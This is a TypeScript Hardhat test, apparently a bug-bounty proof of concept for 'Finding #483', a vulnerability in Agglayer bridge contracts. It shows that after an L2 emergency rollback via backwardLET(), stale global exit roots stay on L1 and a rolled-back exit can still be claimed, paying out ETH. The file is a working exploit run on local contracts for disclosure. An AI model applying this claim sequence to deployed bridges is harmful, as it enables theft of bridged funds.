/**
 * =============================================================================
 * Finding #483 — Stale GER Drain E2E PoC
 * =============================================================================
 *
 * Demonstrates that unclaimed L1 exits remain claimable after an L2 emergency
 * rollback via backwardLET(), because L1 globalExitRootMap entries are never
 * removed.
 *
 * This test deploys all contracts locally on Hardhat (no mainnet fork, no RPC,
 * no .env). L1 GER uses production AgglayerGER (same contract as mainnet
 * 0x580b…3cfb). The vulnerable append-only globalExitRootMap is at
 * contracts/AgglayerGER.sol lines 109–114.
 *
 * -----------------------------------------------------------------------------
 * Prerequisites
 * -----------------------------------------------------------------------------
 *   Node.js >= 18
 *   git
 *
 * -----------------------------------------------------------------------------
 * Install (from a clean checkout)
 * -----------------------------------------------------------------------------
 *   git clone https://github.com/agglayer/agglayer-contracts.git
 *   cd agglayer-contracts
 *   npm install
 *
 * -----------------------------------------------------------------------------
 * Run
 * -----------------------------------------------------------------------------
 *   npx hardhat test test/StaleGERDrainE2E.test.ts
 *
 * Expected output:
 *   1 passing — "PoC: real backwardLET on L2 leaves stale L1 GER claimable..."
 *
 * -----------------------------------------------------------------------------
 * Judge checklist (all asserted in the single test below)
 * -----------------------------------------------------------------------------
 *   [1] L2 bridge-out leaf included in GER recorded on L1
 *   [2] Emergency rollback (backwardLET) removes leaf from L2 LET
 *   [3] Old GER remains present on L1 globalExitRootMap
 *   [4] Claim with stale rollupExitRoot succeeds on L1 after rollback
 *   [5] Claim with post-rollback rollupExitRoot fails (InvalidSmtProof)
 *
 * Contracts under test (deployed fresh each run):
 *   L2: AgglayerBridgeL2, AgglayerGERL2
 *   L1: AgglayerBridge, AgglayerGER
 * =============================================================================
 */

import { expect } from 'chai';
import { ethers, upgrades } from 'hardhat';
import { MTBridge, mtBridgeUtils } from '@0xpolygonhermez/zkevm-commonjs';
import { AgglayerBridge, AgglayerBridgeL2, AgglayerGER, AgglayerGERL2 } from '../typechain-types';

const MerkleTreeBridge = MTBridge;
const { verifyMerkleProof, getLeafValue } = mtBridgeUtils;

const LEAF_TYPE_MESSAGE = 1;
const HEIGHT = 32;
const L2_NETWORK_ID = 100;
const L1_NETWORK_ID = 0;
const INDEX_ROLLUP = L2_NETWORK_ID - 1; // sourceBridgeNetwork = indexRollup + 1

function calculateGlobalExitRoot(mainnetExitRoot: string, rollupExitRoot: string) {
    return ethers.solidityPackedKeccak256(['bytes32', 'bytes32'], [mainnetExitRoot, rollupExitRoot]);
}

function computeGlobalIndex(indexLocal: number, indexRollup: number) {
    return BigInt(indexLocal) + BigInt(indexRollup) * 2n ** 32n;
}

/** Build L1 rollup exit root tree placing `localExitRoot` at `indexRollup`. */
function buildRollupExitRoot(localExitRoot: string, indexRollup: number, slots = 128) {
    const tree = new MerkleTreeBridge(HEIGHT);
    for (let i = 0; i < slots; i++) {
        if (i === indexRollup) {
            tree.add(localExitRoot);
        } else {
            tree.add(ethers.toBeHex(ethers.toQuantity(ethers.randomBytes(32)), 32));
        }
    }
    return { root: tree.getRoot(), proof: tree.getProofTreeByIndex(indexRollup) };
}

describe('Stale GER Drain E2E PoC', () => {
    upgrades.silenceWarnings();

    let l2Bridge: AgglayerBridgeL2;
    let l2Ger: AgglayerGERL2;
    let l1Bridge: AgglayerBridge;
    let l1Ger: AgglayerGER;

    let deployer: any;
    let rollupManager: any;
    let beneficiary: any;
    let emergencyPauser: any;
    let globalExitRootRemover: any;
    let unpauser: any;
    let proxiedTokensManager: any;

    beforeEach(async () => {
        [
            deployer,
            rollupManager,
            beneficiary,
            emergencyPauser,
            globalExitRootRemover,
            unpauser,
            proxiedTokensManager,
        ] = await ethers.getSigners();

        // --- L2 sovereign bridge ---
        const l2BridgeFactory = await ethers.getContractFactory('AgglayerBridgeL2');
        l2Bridge = (await upgrades.deployProxy(l2BridgeFactory, [], {
            initializer: false,
            unsafeAllow: ['constructor', 'missing-initializer', 'missing-initializer-call'],
        })) as unknown as AgglayerBridgeL2;

        const l2GerFactory = await ethers.getContractFactory('AgglayerGERL2');
        l2Ger = (await upgrades.deployProxy(l2GerFactory, [], {
            initializer: false,
            constructorArgs: [l2Bridge.target],
            unsafeAllow: ['constructor', 'missing-initializer', 'state-variable-immutable'],
        })) as unknown as AgglayerGERL2;

        await l2Bridge.initialize(
            L2_NETWORK_ID,
            ethers.ZeroAddress,
            0,
            l2Ger.target,
            ethers.ZeroAddress,
            '0x',
            deployer.address,
            ethers.ZeroAddress,
            false,
            emergencyPauser.address,
            unpauser.address,
            proxiedTokensManager.address,
        );
        await l2Ger.initialize(unpauser.address, globalExitRootRemover.address);

        // --- L1 bridge ---
        const l1BridgeFactory = await ethers.getContractFactory('AgglayerBridge');
        l1Bridge = (await upgrades.deployProxy(l1BridgeFactory, [], {
            initializer: false,
            unsafeAllow: ['constructor', 'missing-initializer', 'missing-initializer-call'],
        })) as unknown as AgglayerBridge;

        const l1GerFactory = await ethers.getContractFactory('AgglayerGER');
        l1Ger = (await upgrades.deployProxy(l1GerFactory, [], {
            initializer: false,
            constructorArgs: [rollupManager.address, l1Bridge.target],
            unsafeAllow: ['constructor', 'state-variable-immutable'],
        })) as unknown as AgglayerGER;
        await l1Ger.initialize();

        await l1Bridge.initialize(
            L1_NETWORK_ID,
            ethers.ZeroAddress,
            ethers.ZeroAddress,
            l1Ger.target,
            rollupManager.address,
            '0x',
        );
    });

    it('PoC: real backwardLET on L2 leaves stale L1 GER claimable for unclaimed exit', async () => {
        const amount = ethers.parseEther('10');
        const metadata = '0x';
        const metadataHash = ethers.keccak256(metadata);

        // L2 needs outbound capacity (LBT) for ETH bridge-out
        await l2Bridge.connect(emergencyPauser).activateEmergencyState();
        await l2Bridge.connect(globalExitRootRemover).setLocalBalanceTree(
            [L1_NETWORK_ID],
            [ethers.ZeroAddress],
            [ethers.parseEther('1000')],
        );
        await l2Bridge.connect(unpauser).deactivateEmergencyState();

        // =========================================================================
        // Phase 1 — L2 bridge-out creates LET leaf; pessimistic proof records GER on L1
        // Judge requirement [1]: L2 bridge-out leaf included in GER recorded on L1
        // =========================================================================
        const leafValue = getLeafValue(
            LEAF_TYPE_MESSAGE,
            L2_NETWORK_ID,
            deployer.address,
            L1_NETWORK_ID,
            beneficiary.address,
            amount,
            metadataHash,
        );

        await l2Bridge.connect(deployer).bridgeMessage(L1_NETWORK_ID, beneficiary.address, true, metadata, {
            value: amount,
        });

        expect(await l2Bridge.depositCount()).to.equal(1n, '[1] L2 LET should have one leaf after bridge-out');

        const localTreeOld = new MerkleTreeBridge(HEIGHT);
        localTreeOld.add(leafValue);
        const localExitRootOld = await l2Bridge.getRoot();
        expect(localExitRootOld).to.equal(localTreeOld.getRoot());

        const proofLocalOld = localTreeOld.getProofTreeByIndex(0);
        const globalIndex = computeGlobalIndex(0, INDEX_ROLLUP);

        const { root: rollupExitRootOld, proof: proofRollupOld } = buildRollupExitRoot(
            localExitRootOld,
            INDEX_ROLLUP,
        );
        const mainnetExitRoot = await l1Ger.lastMainnetExitRoot();
        const gerOld = calculateGlobalExitRoot(mainnetExitRoot, rollupExitRootOld);

        await l1Ger.connect(rollupManager).updateExitRoot(rollupExitRootOld);
        expect(await l1Ger.globalExitRootMap(gerOld)).to.not.equal(
            0,
            '[1] GER_old must be recorded on L1 after pessimistic proof',
        );

        // Beneficiary has NOT claimed on L1 yet
        expect(await l1Bridge.isClaimed(0, L2_NETWORK_ID)).to.equal(false);

        // =========================================================================
        // Phase 2 — Real backwardLET() rolls back the L2 exit
        // Judge requirement [2]: Emergency rollback removes leaf from L2 LET
        // =========================================================================
        await l2Bridge.connect(emergencyPauser).activateEmergencyState();

        const backwardProof = localTreeOld.getProofTreeByIndex(0);
        const emptyFrontier = Array(HEIGHT).fill(ethers.ZeroHash) as [string, ...string[]];

        await expect(
            l2Bridge.connect(globalExitRootRemover).backwardLET(0, emptyFrontier, leafValue, backwardProof),
        ).to.emit(l2Bridge, 'BackwardLET');

        expect(await l2Bridge.depositCount()).to.equal(0n, '[2] L2 LET depositCount must be 0 after backwardLET');

        const localExitRootNew = await l2Bridge.getRoot();
        const emptyLocalTree = new MerkleTreeBridge(HEIGHT);
        expect(localExitRootNew).to.equal(emptyLocalTree.getRoot(), '[2] L2 LET root must be empty after rollback');
        expect(localExitRootNew).to.not.equal(localExitRootOld);

        // L2 GER records new LER locally — does not touch L1 globalExitRootMap
        expect(await l2Ger.lastRollupExitRoot()).to.equal(localExitRootNew);

        await l2Bridge.connect(unpauser).deactivateEmergencyState();

        // Pessimistic proof #2: propagate post-rollback LER to L1
        const { root: rollupExitRootNew } = buildRollupExitRoot(localExitRootNew, INDEX_ROLLUP);
        const gerNew = calculateGlobalExitRoot(mainnetExitRoot, rollupExitRootNew);

        await l1Ger.connect(rollupManager).updateExitRoot(rollupExitRootNew);
        expect(await l1Ger.lastRollupExitRoot()).to.equal(rollupExitRootNew);

        // Judge requirement [3]: Old GER remains present on L1
        expect(await l1Ger.globalExitRootMap(gerOld)).to.not.equal(
            0,
            '[3] GER_old must still be present on L1 after rollback and new proof',
        );
        expect(await l1Ger.globalExitRootMap(gerNew)).to.not.equal(0, '[3] GER_new is also recorded on L1');

        // =========================================================================
        // Phase 3 — L1 claims: post-rollback root fails, stale root succeeds
        // Judge requirement [5]: Claim with new root fails
        // Judge requirement [4]: Claim with stale root succeeds and pays beneficiary
        // =========================================================================
        await expect(
            l1Bridge.claimMessage(
                proofLocalOld,
                proofRollupOld,
                globalIndex,
                mainnetExitRoot,
                rollupExitRootNew,
                L2_NETWORK_ID,
                deployer.address,
                L1_NETWORK_ID,
                beneficiary.address,
                amount,
                metadata,
            ),
        ).to.be.revertedWithCustomError(l1Bridge, 'InvalidSmtProof');

        // Fund L1 bridge so it can pay ETH on claim
        await ethers.provider.send('hardhat_setBalance', [l1Bridge.target, ethers.toBeHex(amount)]);

        const beneficiaryBalanceBefore = await ethers.provider.getBalance(beneficiary.address);

        await expect(
            l1Bridge.claimMessage(
                proofLocalOld,
                proofRollupOld,
                globalIndex,
                mainnetExitRoot,
                rollupExitRootOld,
                L2_NETWORK_ID,
                deployer.address,
                L1_NETWORK_ID,
                beneficiary.address,
                amount,
                metadata,
            ),
        )
            .to.emit(l1Bridge, 'ClaimEvent')
            .withArgs(globalIndex, L2_NETWORK_ID, deployer.address, beneficiary.address, amount);

        const beneficiaryBalanceAfter = await ethers.provider.getBalance(beneficiary.address);
        expect(beneficiaryBalanceAfter - beneficiaryBalanceBefore).to.equal(
            amount,
            '[4] Beneficiary must receive full ETH payout via stale GER',
        );
        expect(await l1Bridge.isClaimed(0, L2_NETWORK_ID)).to.equal(true);

        // Merkle proofs remain valid against the rolled-back (stale) state
        expect(verifyMerkleProof(leafValue, proofLocalOld, 0, localExitRootOld)).to.equal(true);
        expect(verifyMerkleProof(localExitRootOld, proofRollupOld, INDEX_ROLLUP, rollupExitRootOld)).to.equal(true);
    });
});